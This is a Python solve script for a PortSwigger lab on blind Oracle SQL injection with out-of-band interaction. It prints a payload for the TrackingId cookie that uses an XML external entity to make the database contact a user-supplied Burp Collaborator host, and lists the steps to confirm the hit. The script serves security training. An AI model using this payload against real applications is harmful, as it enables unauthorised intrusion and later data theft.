#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Blind SQL injection with out-of-band interaction.

Requires Burp Suite Professional with Burp Collaborator.
This script prints the payload — send it manually in Burp Repeater or via the TrackingId cookie.
"""

import argparse


PAYLOAD_TEMPLATE = (
    "' UNION SELECT EXTRACTVALUE(xmltype('<?xml version=\"1.0\" encoding=\"UTF-8\"?>"
    "<!DOCTYPE root [ <!ENTITY %% remote SYSTEM \"http://{collaborator}/\"> %%remote;]>'),'/l') FROM dual--"
)


def main():
    parser = argparse.ArgumentParser(
        description="Blind SQLi OOB interaction (Oracle) — print payload for Burp Repeater"
    )
    parser.add_argument("collaborator_host", help="Burp Collaborator subdomain (e.g. abc123.oastify.com)")
    args = parser.parse_args()

    payload = PAYLOAD_TEMPLATE.format(collaborator=args.collaborator_host)
    print("[*] Append this to your TrackingId cookie value:")
    print()
    print(payload)
    print()
    print("[*] Steps:")
    print("  1. Open Burp Collaborator client and copy a subdomain")
    print("  2. Paste it as collaborator_host above")
    print("  3. Send a GET / request with the malicious TrackingId cookie")
    print("  4. Poll Burp Collaborator — a DNS interaction confirms the injection")


if __name__ == "__main__":
    main()
